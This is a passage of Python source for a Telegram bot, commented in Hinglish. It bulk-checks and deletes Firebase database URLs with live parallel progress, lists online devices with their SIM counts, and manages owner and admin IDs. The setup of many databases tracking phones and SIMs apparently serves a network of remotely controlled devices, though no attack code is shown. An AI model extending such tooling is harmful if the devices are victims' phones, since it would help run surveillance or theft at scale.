            info["total"] = r.get("total", 0) or 0
            if info["status"] == 200:
                _lane("ok", 100)
                return ("alive", info)
        except Exception as e:
            log.warning(f"fb check attempt {attempt + 1} failed for {fb_url}: {e}")
        if attempt < retries - 1:
            await asyncio.sleep(0.3)   # rate-limit se bachne ke liye
    _lane("dead", 100)
    return ("dead", info)


async def parallel_check(fb_list, concurrency: int = FB_REMOVE_LANES,
                         chunk_size: int = FB_REMOVE_CHUNK) -> list:
    """Poori firebase list ko bounded-parallel, CHUNKS mein check karo.

    get_all_online_devices() jaisa hi pattern — semaphore se limit, taaki
    hazaron URLs ek saath DB ko hammer na karein.
    """
    sem = asyncio.Semaphore(concurrency)

    async def one(fb: dict):
        async with sem:
            try:
                outcome, info = await check_firebase_with_retry(fb.get("url", ""))
            except Exception as e:
                log.error(f"remove-check failed for {fb.get('id')}: {e}")
                outcome = "dead"
                info = {"url": fb.get("url", ""), "status": 0, "online": 0,
                        "total": 0}
            return {
                "id": fb.get("id"),
                "label": fb.get("label") or fb.get("url", ""),
                "url": info.get("url", ""),
                "status": info.get("status", 0),
                "online": info.get("online", 0),
                "total": info.get("total", 0),
                "outcome": outcome,
            }

    out = []
    total = len(fb_list)
    for start in range(0, total, chunk_size):
        chunk = fb_list[start:start + chunk_size]
        results = await asyncio.gather(*[one(fb) for fb in chunk], return_exceptions=True)
        out.extend([r for r in results if isinstance(r, dict)])
        log.info(f"remove-check: {min(start + chunk_size, total)}/{total} done")
    return out


def _fb_classify(mode: str, results: list) -> tuple:
    """Grouped check results -> (remove_ids, labels, alive, dead, zero).

    Reuse ke liye rakha gaya public helper — classification rule wahi hai jo
    _fb_live_run ke andar hai (200 OK + device>0 = alive, genuinely empty =
    zero, 200 OK na mile = dead). 'all' mode check hi nahi karta.
    """
    remove_ids, labels = [], {}
    c_alive = c_dead = c_zero = 0
    for r in results:
        fid = r.get("id")
        if not fid:
            continue
        label = r.get("label") or r.get("url", "")
        online = r.get("online") or 0
        # ⚠️ bada DB (total > 0) jiska device count load nahi hota -> keep
        if r.get("outcome") == "alive" and (online > 0 or (r.get("total") or 0) > 0):
            c_alive += 1
            labels[fid] = label
            continue
        if r.get("outcome") != "alive":
            c_dead += 1
            if mode == "dead":
                remove_ids.append(fid)
                labels[fid] = label
            continue
        c_zero += 1
        if mode == "zero":
            remove_ids.append(fid)
            labels[fid] = label
    return remove_ids, labels, c_alive, c_dead, c_zero


async def _fb_check_and_classify(mode: str, fbs: list, lanes: dict,
                                 progress: dict = None, started: float = None) -> tuple:
    """CHUNKS of FB_REMOVE_CHUNK, har chunk me POOL worker = FB_REMOVE_LANES.

    Har worker apna lane number pakadta hai, isliye progress me 55 parallel
    lines ka live status dikhta hai (kaunsa lane kya kar raha hai + us line
    ka apna loading bar + percentage).

    progress (optional): {"batch","batches","phase","counts"} — live update
    ke liye; yahan counts turant badhte hain (har result par).
    """
    total = len(fbs)
    remove_ids, labels = [], {}
    c_alive = c_dead = c_zero = 0
    n_batches = max(1, (total + FB_REMOVE_CHUNK - 1) // FB_REMOVE_CHUNK)

    def _next_item():
        # chunk enumerator; chunk khatam -> None (worker lane free ho jaata hai)
        with _q_lock[0]:
            return _q[0].popleft() if _q[0] else None

    _q = [collections.deque()]
    _q_lock = [asyncio.Lock()]
    _res = [[None]]

    for base in range(0, total, FB_REMOVE_CHUNK):
        chunk = fbs[base:base + FB_REMOVE_CHUNK]
        _q[0] = collections.deque(enumerate(chunk))
        # per-chunk results — gather ke BAAD classify (nested def ke andar
        # outer local ko rebind karne se bachne ke liye mutable list)
        _res[0] = [None] * len(chunk)
        if progress is not None:
            progress["batch"] = min(n_batches, base // FB_REMOVE_CHUNK + 1)
            progress["batches"] = n_batches

        def _bump(_kind: str = ""):
            # counts ko turant progress me daal do (live update ke liye)
            if progress is not None:
                progress["counts"] = {"alive": c_alive, "dead": c_dead,
                                      "zero": c_zero}

        async def worker(lane_no: int):
            try:
                while True:
                    item = _next_item()
                    if item is None:
                        # ⚠️ lane ko dict se NAHI hataate — warna 55 lines
                        #    message render hote waqt gayab ho jaati hain.
                        #    ✅/💀 mark bhi bachaya jaata hai (warna result
                        #    dikhne ke bajaye ⚪ ho jaata hai).
                        prev = lanes.get(lane_no) or {}
                        lanes[lane_no] = {
                            "url": prev.get("url", ""),
                            "pct": prev.get("pct", 100),
                            "state": prev.get("state", "idle")}
                        return
                    idx, fb = item
                    lanes[lane_no] = {"url": fb.get("url", ""), "pct": 0,
                                      "state": "run"}
                    try:
                        outcome, info = await check_firebase_with_retry(
                            fb.get("url", ""), lanes=lanes, lane=lane_no)
                    except Exception as e:
                        log.error(f"remove-check lane {lane_no} failed: {e}")
                        outcome = "dead"
                        info = {"url": fb.get("url", ""), "status": 0,
                                "online": 0, "total": 0}
                    # lane ke andar hi result record karo (koi shared counter nahi)
                    lanes[lane_no] = {"url": info.get("url", ""), "pct": 100,
                                      "state": "ok" if outcome == "alive" else "dead"}
                    # result ko wapas de do
                    _res[0][idx] = {
                        "id": fb.get("id"),
                        "label": fb.get("label") or fb.get("url", ""),
                        "url": info.get("url", ""),
                        "status": info.get("status", 0),
                        "online": info.get("online", 0),
                        "total": info.get("total", 0),
                        "outcome": outcome,
                    }
            except asyncio.CancelledError:
                raise

        pool = min(FB_REMOVE_LANES, len(chunk), FB_REMOVE_CHUNK)
        await asyncio.gather(*[worker(n + 1) for n in range(pool)])
        # classification rule sirf EK jagah: _fb_classify
        c_res = [r for r in _res[0] if r]
        ids_c, lab_c, n_alive, n_dead, n_zero = _fb_classify(mode, c_res)
        remove_ids.extend(ids_c)
        labels.update(lab_c)
        c_alive += n_alive
        c_dead += n_dead
        c_zero += n_zero
        del c_res
        _bump()
        await asyncio.sleep(0.1)      # event loop ko breath

    return remove_ids, labels, c_alive, c_dead, c_zero


async def _fb_checked_plan(mode: str, fbs: list, lanes: dict = None,
                           progress: dict = None) -> dict:
    """mode ke hisaab se kaunse firebase remove honge — scanner pause ke saath.

    'all'  -> koi check nahi (fast), saare remove.
    'dead' -> 3-attempt check; 200 OK na de -> remove.
    'zero' -> 200 OK + 0 device -> remove (bada DB data-loss se bacha).

    Returns {"mode","total","remove_ids","labels","accidental","checked",
             "alive","dead","zero"}
    """
    total = len(fbs)
    plan = {
        "mode": mode, "total": total, "remove_ids": [], "labels": {},
        "accidental": [], "checked": 0, "alive": 0, "dead": 0, "zero": 0,
    }

    # Bulk check ke dauraan background scanner pause (existing helper).
    busy = False
    try:
        bulk_add_begin()
        busy = True
    except Exception as e:
        log.warning(f"bulk_add_begin failed: {e}")
    try:
        if mode == "all":
            for fb in fbs:
                fid = fb.get("id")
                if fid:
                    plan["remove_ids"].append(fid)
                    plan["labels"][fid] = fb.get("label") or fb.get("url", "")
            plan["checked"] = total
            return plan

        remove_ids, labels, c_alive, c_dead, c_zero = await _fb_check_and_classify(
            mode, fbs, lanes if lanes is not None else {}, progress=progress)
        plan["remove_ids"] = remove_ids
        plan["labels"] = labels
        plan["alive"], plan["dead"], plan["zero"] = c_alive, c_dead, c_zero
        plan["checked"] = total
        # selection logic se alive (device>0) kabhi remove list me nahi aata,
        # isliye accidental hamesha empty — safety net ke liye key rehti hai.
        plan["accidental"] = []
        return plan
    finally:
        if busy:
            try:
                bulk_add_end()
            except Exception as e:
                log.warning(f"bulk_add_end failed: {e}")


def _remove_control_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(inline_keyboard=[
        [btn("Remove All", "fb_remove_all", EMOJI_CROSS, "🗑️", color="red")],
        [btn("Remove Dead Only", "fb_remove_dead", EMOJI_CROSS, "💀", color="red")],
        [btn("Remove 0 Device", "fb_remove_zero", EMOJI_CROSS, "📵", color="red")],
        [btn("Back", "owner:fb:menu:0", EMOJI_GEAR, "⬅️", color="red")],
    ])


def _remove_confirm_kb(mode: str) -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(inline_keyboard=[
        [btn("Yes, Remove", f"fb_confirm_{mode}", EMOJI_CHECK, "✅", color="green")],
        [btn("Cancel", "fb_remove_control", EMOJI_CROSS, "❌", color="red")],
    ])


def _fb_apply_remove(remove_ids: list) -> dict:
    """Existing storage + caches se firebase hatao (owner_fb_del jaisa hi).

    Returns {"removed_ids": [...], "remaining": int}
    """
    global CACHED_DEVICES, FB_DEVICE_COUNTS
    d = load()
    before_ids = [fb.get("id") for fb in d.get("firebases", []) if fb.get("id")]
    kill = set(remove_ids or [])
    kept = [fb for fb in d.get("firebases", []) if fb.get("id") not in kill]
    d["firebases"] = kept
    save(d)
    # caches cleanup — exactly jo owner_fb_del karta hai
    CACHED_DEVICES = [dev for dev in CACHED_DEVICES if dev.get("fb_id") not in kill]
    for fid in kill:
        FB_DEVICE_COUNTS.pop(fid, None)
    after_ids = {fb.get("id") for fb in kept}
    return {
        "removed_ids": [i for i in before_ids if i not in after_ids],
        "remaining": len(kept),
    }


def _fb_remove_report_text(mode: str, plan: dict, removed_labels: list,
                           accidental: list, seconds: float) -> str:
    total = plan.get("total", 0)
    removed = len(removed_labels)
    kept = max(0, total - removed)

    lines = [
        f"╭━━━ ✦ ✅ {sc('remove complete')} ✦ ━━━╮",
        "",
        f"📊 {sc('remove summary')}:",
        "━━━━━━━━━━━━━━━━━━",
        f"📦 {sc('total')}: {total}",
        f"🗑️ {sc('removed')}: {removed}",
        f"✅ {sc('kept')}: {kept}",
        "",
        "━━━━━━━━━━━━━━━━━━",
        f"🗑️ {sc('removed list')}:",
    ]
    shown = removed_labels[:10]
    for name in shown:
        # <code> ke andar rakha hai taaki esc() ke entities (&amp; &lt;) ko
        # style_text chhu na sake — warna wo "&Lᴛ;" jaisa toot jaata.
        lines.append(f"• <code>{esc(name)}</code>")
    if removed:
        if not shown:
            lines.append(f"• <code>id only</code> ({removed})")
        extra = removed - len(shown)
        if extra > 0:
            lines.append(f"<i>+{extra} more</i>")
    else:
        lines.append("<i>—</i>")

    if accidental:
        lines.append("")
        lines.append(f"⚠️ {sc('accidental removed')}:")
        for name in accidental[:10]:
            lines.append(f"• <code>{esc(name)}</code>")

    lines += [
        "",
        "━━━━━━━━━━━━━━━━━━",
        f"⏱️ {sc('time taken')}: {seconds:.1f}s",
        "",
        f"╰━━━ ✦ {sc('meena network')} ✦ ━━━╯",
    ]
    return "\n".join(lines)


def _sc_len(text) -> int:
    n = 0
    for ch in str(text or ""):
        if "\u1d00" <= ch <= "\u1d7f" or "\u0250" <= ch <= "\u02af":
            n += 1
        elif ord(ch) > 0x1F000:
            n += 2
        else:
            n += 1
    return n


def _bar(pct, width: int = 20) -> str:
    """ASCII loading bar: [████████░░░░░░░░░░░░]"""
    try:
        pct = max(0, min(100, int(pct)))
    except Exception:
        pct = 0
    filled = pct * width // 100
    return "[" + "█" * filled + "░" * (width - filled) + "]"


def _fb_clip(text, width: int = 22) -> str:
    """URL ko chhota karo taaki progress line lambi na ho (Telegram limit).

    HTML-parse todne wale chars (& < >) hata diye jaate hain — message
    parse_mode="HTML" se bheja jaata hai.
    """
    text = str(text or "").replace("https://", "").replace("http://", "").rstrip("/")
    text = text.replace("&", "").replace("<", "").replace(">", "")
    run, out = 0, []
    for ch in text:
        w = _sc_len(ch)
        if run + w > width:
            break
        out.append(ch)
        run += w
    clipped = "".join(out)
    if len(clipped) < len(text):
        clipped = clipped[:-1] + "…"
    return clipped or "—"


def _fb_progress_text(started: float, checked: int, total: int, counts: dict,
                      batch: int, batches: int, lanes: dict) -> str:
    """LIVE progress message: bar + timer + counters + parallel lanes.

    Sirf WAHI lanes dikhti hain jinhe asli kaam mila hai. Chunk = 55 lanes =
    FB_REMOVE_LANES, isliye 55 se zyada kabhi nahi hoti. Jo lane free hai
    uski line nahi banti — koi fake '--' line nahi.
    """
    elapsed = max(0.0, time.time() - started)
    pct = (checked * 100 // total) if total else 100
    eta = int(elapsed / checked * total) if (checked and total) else int(elapsed)
    lines = [
        f"╭━━━ ✦ ⏳ {sc('removing')}... ✦ ━━━╮",
        "",
        f"📊 {sc('progress')}:",
        f"{_bar(pct, 20)} {pct}%",
        "",
        f"⏱️ {sc('time')}: {int(elapsed)}s / ~{eta}s",
        f"🔢 {sc('checked')}: {checked} / {total}",
        f"✅ {sc('alive')}: {counts.get('alive', 0)}",
        f"💀 {sc('dead')}: {counts.get('dead', 0)}",
        f"📵 0 {sc('device')}: {counts.get('zero', 0)}",
        "",
        "━━━━━━━━━━━━━━━━━━",
        f"📋 {sc('current status')}:",
    ]
    for no in sorted(lanes):
        info = lanes.get(no) or {}
        mark = {"run": "🔄", "ok": "✅", "dead": "💀"}.get(info.get("state"), "🔄")
        lines.append(f" {mark} [{no:>2}] {_bar(info.get('pct', 0), 6)} "
                     f"{_fb_clip(info.get('url', ''), 22)}")
    lines += [
        "",
        f"🔄 {sc('batch')} {batch}/{batches} ({sc('chunk')} {FB_REMOVE_CHUNK}, "
        f"{FB_REMOVE_LANES} {sc('parallel')})",
        "",
        f"╰━━━ ✦ {sc('meena network')} ✦ ━━━╯",
    ]
    return "\n".join(lines)


async def _fb_edit_progress(target, text: str) -> bool:
    """LIVE progress edit — koi disk write nahi, sirf Telegram edit.

    Return False agar ye message ab edit nahi ho sakta (message delete ho
    gaya / duplicate content / flood); caller us par bhi chalta rahega.
    """
    try:
        await target.edit_text(text, parse_mode="HTML")
        return True
    except TelegramBadRequest as e:
        if "message is not modified" in str(e).lower():
            return True
        return False
    except TelegramRetryAfter as e:
        await asyncio.sleep(int(getattr(e, "retry_after", 3) or 3))
        return False
    except Exception as e:
        log.warning(f"progress edit skipped: {e}")
        return False


async def _fb_live_run(cq: CallbackQuery, mode: str, fbs: list,
                       status_msg) -> dict:
    """Remove flow — LIVE progress ke saath (sab kuch isi async function me).

    - chunk FB_REMOVE_CHUNK (50), lanes FB_REMOVE_LANES (55)
    - progress update: har chunk ke baad + ~2.5s tak, Telegram rate-limit safe
    - koi background task/thread nahi -> sirf await (event-driven)
    - status_msg naya bheja jaata hai, phir wahi edit hota hai
    """
    lanes = {}
    total = len(fbs)
    batches = max(1, (total + FB_REMOVE_CHUNK - 1) // FB_REMOVE_CHUNK)
    progress = {"batch": 1, "batches": batches,
                "counts": {"alive": 0, "dead": 0, "zero": 0}, "done": 0}
    counts = progress["counts"]
    started = time.time()
    last_edit = 0.0

    # pehla frame turant bhej do (0%)
    await _fb_edit_progress(
        status_msg,
        _fb_progress_text(started, 0, total, counts, 1, batches, {}))

    def _checked() -> int:
        return min(total, counts["alive"] + counts["dead"] + counts["zero"])

    my_plan = {"mode": mode, "total": total, "remove_ids": [],
               "labels": {}, "accidental": [], "checked": 0,
               "alive": 0, "dead": 0, "zero": 0}

    # Bulk check ke dauraan background scanner pause (existing helper)
    busy = False
    try:
        bulk_add_begin()
        busy = True
    except Exception as e:
        log.warning(f"bulk_add_begin failed: {e}")

    try:
        if mode == "all":
            # koi check nahi — saare remove. Sirf ek progress frame.
            for fb in fbs:
                fid = fb.get("id")
                if fid:
                    my_plan["remove_ids"].append(fid)
                    my_plan["labels"][fid] = fb.get("label") or fb.get("url", "")
            my_plan["checked"] = total
            await _fb_edit_progress(
                status_msg,
                _fb_progress_text(started, total, total, counts, batches,
                                  batches, {}))
        else:
            # 50-50 ke chunks; har chunk ke baad progress edit
            remove_ids, labels = [], {}
            c_alive = c_dead = c_zero = 0

            for base in range(0, total, FB_REMOVE_CHUNK):
                chunk = fbs[base:base + FB_REMOVE_CHUNK]
                q = collections.deque(enumerate(chunk))
                q_lock = asyncio.Lock()
                results = [None] * len(chunk)

                async def worker(lane_no: int):
                    while True:
                        async with q_lock:
                            if not q:
                                # lane dict se NAHI hataate — warna render ke
                                # waqt lines me se kuch gayab ho jaati hain.
                                # ✅/💀 mark bhi bachao (⚪ se overwrite na ho)
                                prev = lanes.get(lane_no) or {}
                                lanes[lane_no] = {
                                    "url": prev.get("url", ""),
                                    "pct": prev.get("pct", 100),
                                    "state": prev.get("state", "idle")}
                                return
                            idx, fb = q.popleft()
                        lanes[lane_no] = {"url": fb.get("url", ""), "pct": 0,
                                          "state": "run"}
                        try:
                            outcome, info = await check_firebase_with_retry(
                                fb.get("url", ""), lanes=lanes, lane=lane_no)
                        except Exception as e:
                            log.error(f"remove-check lane {lane_no} failed: {e}")
                            outcome = "dead"
                            info = {"url": fb.get("url", ""), "status": 0,
                                    "online": 0, "total": 0}
                        lanes[lane_no] = {
                            "url": info.get("url", ""), "pct": 100,
                            "state": "ok" if outcome == "alive" else "dead"}
                        results[idx] = {
                            "id": fb.get("id"),
                            "label": fb.get("label") or fb.get("url", ""),
                            "url": info.get("url", ""),
                            "online": info.get("online", 0) or 0,
                            "total": info.get("total", 0) or 0,
                            "outcome": outcome,
                        }

                pool = min(FB_REMOVE_LANES, len(chunk), FB_REMOVE_CHUNK)
                await asyncio.gather(*[worker(n + 1) for n in range(pool)])

                # chunk ke results classify karo + live counters
                # (classification rule sirf EK jagah: _fb_classify)
                c_res = [r for r in results if r]
                ids_c, lab_c, n_alive, n_dead, n_zero = _fb_classify(mode, c_res)
                remove_ids.extend(ids_c)
                labels.update(lab_c)
                c_alive += n_alive
                c_dead += n_dead
                c_zero += n_zero
                del c_res

                counts["alive"], counts["dead"], counts["zero"] = \
                    c_alive, c_dead, c_zero
                progress["done"] = _checked()
                progress["batch"] = min(batches, base // FB_REMOVE_CHUNK + 1)
                del results, q

                # ━━━ LIVE UPDATE (chunk ke baad, 2.5s gap) ━━━
                now = time.time()
                if now - last_edit >= 2.5:
                    last_edit = now
                    await _fb_edit_progress(
                        status_msg,
                        _fb_progress_text(started, _checked(), total, counts,
                                          progress["batch"], batches, lanes))
                await asyncio.sleep(0.1)      # event loop ko breath

            my_plan["remove_ids"] = remove_ids
            my_plan["labels"] = labels
            my_plan["alive"], my_plan["dead"], my_plan["zero"] = \
                c_alive, c_dead, c_zero
            my_plan["checked"] = _checked()

        # aakhri frame guarantee — 2.5s gap ki wajah se 100% chhoot na jaye
        try:
            await _fb_edit_progress(
                status_msg,
                _fb_progress_text(started, total, total, counts, batches,
                                  batches, lanes))
        except Exception as e:
            log.warning(f"final progress frame skipped: {e}")

        lanes.clear()
        return my_plan
    finally:
        if busy:
            try:
                bulk_add_end()
            except Exception as e:
                log.warning(f"bulk_add_end failed: {e}")


async def _safe_edit(cq: CallbackQuery, text: str, markup=None) -> bool:
    """Edit karo, aur agar 'message is not modified' jaisa error aaye to
    naya message bhej do — bot kabhi crash na ho."""
    try:
        await cq.message.edit_text(text, reply_markup=markup, parse_mode="HTML")
        return True
    except TelegramBadRequest:
        try:
            await cq.message.answer(text, reply_markup=markup, parse_mode="HTML")
            return True
        except Exception as e:
            log.error(f"remove-control edit/answer failed: {e}")
            return False
    except Exception as e:
        log.error(f"remove-control edit failed: {e}")
        return False


def _owner_guard(cq: CallbackQuery):
    """Owner check — owner nahi to alert + False."""
    d = load()
    if not is_owner(cq.from_user.id, d):
        return None
    return d

@R.callback_query(F.data == "fb_remove_control")
async def fb_remove_control(cq: CallbackQuery, state: FSMContext):
    if _owner_guard(cq) is None:
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    try:
        await state.clear()
        d = load()
        total = len(d.get("firebases", []))
        await _safe_edit(
            cq,
            f"╭━━━ ✦ {sc('remove control')} ✦ ━━━╮\n\n"
            f"🗑️ {sc('choose remove option')}:\n\n"
            f"⚠️ {sc('guidance note')}:\n"
            f"{FB_REMOVE_GUIDE}\n\n"
            f"📦 {sc('total firebase')}: <b>{total}</b>\n\n"
            f"╰━━━ ✦ {sc('meena network')} ✦ ━━━╯",
            _remove_control_kb(),
        )
        await cq.answer()
    except Exception as e:
        log.error(f"fb_remove_control failed: {e}")
        await cq.answer(f"❌ Error: {str(e)[:120]}", show_alert=True)

@R.callback_query(F.data.in_({"fb_remove_all", "fb_remove_dead", "fb_remove_zero"}))
async def fb_remove_confirm(cq: CallbackQuery, state: FSMContext):
    if _owner_guard(cq) is None:
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    try:
        await state.clear()
        mode = cq.data.rsplit("_", 1)[-1]          # all / dead / zero
        d = load()
        fbs = d.get("firebases", [])
        if not fbs:
            await cq.answer("📭 Koi firebase nahi hai!", show_alert=True)
            return
        await cq.answer("⏳ Checking...")

        # Confirm ke liye counts — LIVE engine se hi nikaalte hain, taaki
        # bada list do baar check na ho aur user ko progress dikhe.
        try:
            status_msg = await cq.message.answer(
                _fb_progress_text(time.time(), 0, len(fbs),
                                  {"alive": 0, "dead": 0, "zero": 0}, 1,
                                  max(1, (len(fbs) + FB_REMOVE_CHUNK - 1)
                                      // FB_REMOVE_CHUNK), {}),
                parse_mode="HTML")
        except Exception as e:
            log.error(f"confirm progress message failed: {e}")
            status_msg = None

        if status_msg is not None:
            plan = await _fb_live_run(cq, mode, fbs, status_msg)
            try:
                await status_msg.delete()
            except Exception:
                pass
        else:
            plan = await _fb_checked_plan(mode, fbs)
        total = plan.get("total", 0)
        remove_count = len(plan.get("remove_ids", []))
        keep_count = max(0, total - remove_count)
        desc = FB_REMOVE_MODES.get(mode, {}).get("desc", mode)
        mode_info = FB_REMOVE_MODES.get(mode, {})
        gnote = mode_info.get("note", "")
        gnote2 = mode_info.get("note2", "")
        note = ""
        if mode == "zero":
            note = f"\n<i>({sc('only verified empty dbs — big databases are kept')})</i>"

        await _safe_edit(
            cq,
            f"╭━━━ ✦ ⚠️ {sc('confirm')} ✦ ━━━╮\n\n"
            f"⚠️ {sc('are you sure')}?\n"
            f"{sc('you are about to remove')}:\n"
            f"<b>{sc(desc)}</b>{note}\n\n"
            f"📊 {sc('total')}: <b>{total}</b> {sc('firebase')}\n"
            f"🗑️ {sc('will remove')}: <b>{remove_count}</b>\n"
            f"✅ {sc('will keep')}: <b>{keep_count}</b>\n\n"
            f"━━━━━━━━━━━━━━━━━━\n"
            f"📋 {sc('guidance note')}:\n"
            f"• {gnote}\n"
            f"• {gnote2}\n\n"
            f"⚠️ {sc('this action cannot be undone')}!\n\n"
            f"╰━━━ ✦ {sc('meena network')} ✦ ━━━╯",
            _remove_confirm_kb(mode),
        )
    except Exception as e:
        log.error(f"fb_remove_confirm({cq.data}) failed: {e}")
        await cq.answer(f"❌ Error: {str(e)[:120]}", show_alert=True)

@R.callback_query(F.data.startswith("fb_confirm_"))
async def fb_remove_execute(cq: CallbackQuery, state: FSMContext):
    if _owner_guard(cq) is None:
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    try:
        await state.clear()
        mode = cq.data.rsplit("_", 1)[-1]          # all / dead / zero
        if mode not in FB_REMOVE_MODES:
            await cq.answer("❌ Invalid option!", show_alert=True)
            return
        d = load()
        fbs = d.get("firebases", [])
        if not fbs:
            await cq.answer("📭 Koi firebase nahi hai!", show_alert=True)
            return
        await cq.answer("⏳ Working...")

        started = time.time()
        # LIVE progress ke liye naya message — phir wahi edit hota rahega
        try:
            status_msg = await cq.message.answer(
                _fb_progress_text(started, 0, len(fbs),
                                  {"alive": 0, "dead": 0, "zero": 0}, 1,
                                  max(1, (len(fbs) + FB_REMOVE_CHUNK - 1)
                                      // FB_REMOVE_CHUNK), {}),
                parse_mode="HTML")
        except Exception as e:
            log.error(f"progress message failed: {e}")
            status_msg = cq.message

        plan = await _fb_live_run(cq, mode, fbs, status_msg)
        remove_ids = plan.get("remove_ids", [])
        labels = plan.get("labels", {})
        accidental = list(plan.get("accidental", []))
        removed_labels = [labels.get(i, str(i)) for i in remove_ids]

        if remove_ids:
            _fb_apply_remove(remove_ids)
            # after snapshot -> before/after diff hi final truth hai
            d2 = load()
            still_ids = {fb.get("id") for fb in d2.get("firebases", [])}
            removed_labels = [labels.get(i, str(i)) for i in remove_ids if i not in still_ids]

        seconds = time.time() - started
        await _safe_edit(
            cq,
            _fb_remove_report_text(mode, plan, removed_labels, accidental, seconds),
            InlineKeyboardMarkup(inline_keyboard=[
                [btn("Back", "fb_remove_control", EMOJI_GEAR, "⬅️", color="red")]
            ]),
        )
    except Exception as e:
        log.error(f"fb_remove_execute({cq.data}) failed: {e}")
        await cq.answer(f"❌ Remove failed: {str(e)[:120]}", show_alert=True)

@R.callback_query(F.data == "owner:stats")
async def owner_stats_cb(cq: CallbackQuery, state: FSMContext):
    await state.clear()
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    await cq.answer("⏳ Fetching...")

    current_fb_ids = {fb["id"] for fb in d.get("firebases", [])}
    global CACHED_DEVICES, FB_DEVICE_COUNTS
    CACHED_DEVICES = [dev for dev in CACHED_DEVICES if dev.get("fb_id") in current_fb_ids]
    stale = [k for k in FB_DEVICE_COUNTS if k not in current_fb_ids]
    for k in stale:
        FB_DEVICE_COUNTS.pop(k, None)

    devices = get_cached_devices()
    if not devices:
        devices = await get_all_online_devices(d)

    stats_text = api_stats_text(d)
    dev_lines = [f"\n{em(EMOJI_CHECK, '🟢')} <b>Online Devices ({len(devices)})</b>\n"]
    if not devices:
        dev_lines.append(f"  {em(EMOJI_WARNING, '😴')} Koi device online nahi")
    for dv in devices:
        dev_lines.append(
            f"  {em(EMOJI_PHONE, '📱')} <b>{dv['dev_name'][:20]}</b>\n"
            f"     {em(EMOJI_FIRE, '🔥')} {dv['fb_label'][:25]}\n"
            f"     {em(EMOJI_STAR, '📶')} SIMs: {len(dv['sims']) or 1}"
        )
    full = stats_text + "\n" + "\n".join(dev_lines)

    if len(full) > 4000:
        full = full[:3990] + "\n<i>...truncated</i>"

    await cq.message.edit_text(
        full,
        reply_markup=kb([
            (f"{sc('refresh')}", "owner:stats"),
            (f"{sc('back')}", "owner:home")
        ]),
        parse_mode="HTML"
    )

@R.callback_query(F.data == "owner:owners:menu")
async def owner_owners_menu(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    owners = d.get("owners", [])
    await cq.message.edit_text(
        f"{em(EMOJI_CROWN, '👑')} <b>Super Admins</b>\n\nTotal: <b>{len(owners)}/6</b>",
        reply_markup=owners_menu_kb(d),
        parse_mode="HTML"
    )

@R.callback_query(F.data == "owner:owners:add")
async def owner_owners_add_start(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    if len(d.get("owners", [])) >= 6:
        await cq.answer("❌ Max 6!", show_alert=True)
        return
    await state.set_state(S.add_owner)
    await cq.message.edit_text(
        f"{em(EMOJI_CROWN, '👑')} <b>Add Super Admin</b>\n\nSuper Admin Chat ID bhejo:",
        reply_markup=kb([(f"{sc('cancel')}", "owner:owners:menu")]),
        parse_mode="HTML"
    )

@R.message(S.add_owner)
async def owner_owners_add_done(msg: Message, state: FSMContext):
    d = load()
    if not is_owner(msg.from_user.id, d):
        await state.clear()
        return
    try:
        new_id = int(msg.text.strip())
    except:
        await msg.answer(f"{em(EMOJI_CROSS, '❌')} Valid Chat ID bhejo.", parse_mode="HTML")
        return
    if is_owner(new_id, d):
        await state.clear()
        await msg.answer(f"{em(EMOJI_WARNING, '⚠️')} Already super admin!", reply_markup=owners_menu_kb(d), parse_mode="HTML")
        return
    if len(d.get("owners", [])) >= 6:
        await state.clear()
        await msg.answer(f"{em(EMOJI_CROSS, '❌')} Max 6!", reply_markup=owners_menu_kb(d), parse_mode="HTML")
        return
    d["owners"].append(new_id)
    save(d)
    await state.clear()
    await msg.answer(
        f"{em(EMOJI_CHECK, '✅')} <b>Super Admin Added!</b>\n<code>{new_id}</code>",
        reply_markup=owners_menu_kb(load()),
        parse_mode="HTML"
    )
    try:
        await msg.bot.send_message(new_id, f"{em(EMOJI_CROWN, '🔱')} <b>Aapko Super Admin bana diya gaya!</b>\n/start karein.", parse_mode="HTML")
    except: pass

@R.callback_query(F.data.startswith("owner:owners:del:"))
async def owner_owners_del(cq: CallbackQuery, state: FSMContext):
    d = load()
    uid = cq.from_user.id
    del_id = int(cq.data.split("owner:owners:del:", 1)[1])
    if not is_owner(uid, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    if del_id == MAIN_OWNER or del_id in SUPER_ADMINS:
        await cq.answer("❌ Main owner / Hardcoded Super Admin remove nahi ho sakta!", show_alert=True)
        return
    if del_id in d["owners"]:
        d["owners"].remove(del_id)
        save(d)
        await cq.answer("🗑 Removed!")
    await cq.message.edit_text(
        f"{em(EMOJI_CROWN, '👑')} <b>Owners</b>\n\nTotal: <b>{len(d['owners'])}/6</b>",
        reply_markup=owners_menu_kb(d),
        parse_mode="HTML"
    )

@R.callback_query(F.data == "owner:admins:menu")
async def owner_admins_menu(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    admins = d.get("admins", [])
    await cq.message.edit_text(
        f"{em(EMOJI_SHIELD, '🛡')} <b>Admins</b>\n\nTotal: <b>{len(admins)}</b>",
        reply_markup=admins_menu_kb(d),
        parse_mode="HTML"
    )

@R.callback_query(F.data == "owner:admins:add")
async def owner_admins_add_start(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    await state.set_state(S.add_admin)
    await cq.message.edit_text(
        f"{em(EMOJI_SHIELD, '🛡')} <b>Add Admin</b>\n\nTelegram User ID bhejo:",
        reply_markup=kb([(f"{sc('cancel')}", "owner:admins:menu")]),
        parse_mode="HTML"
    )

@R.message(S.add_admin)
async def owner_admins_add_done(msg: Message, state: FSMContext):
    d = load()
    if not is_owner(msg.from_user.id, d):
        await state.clear()
        return
    try:
        new_id = int(msg.text.strip())
    except:
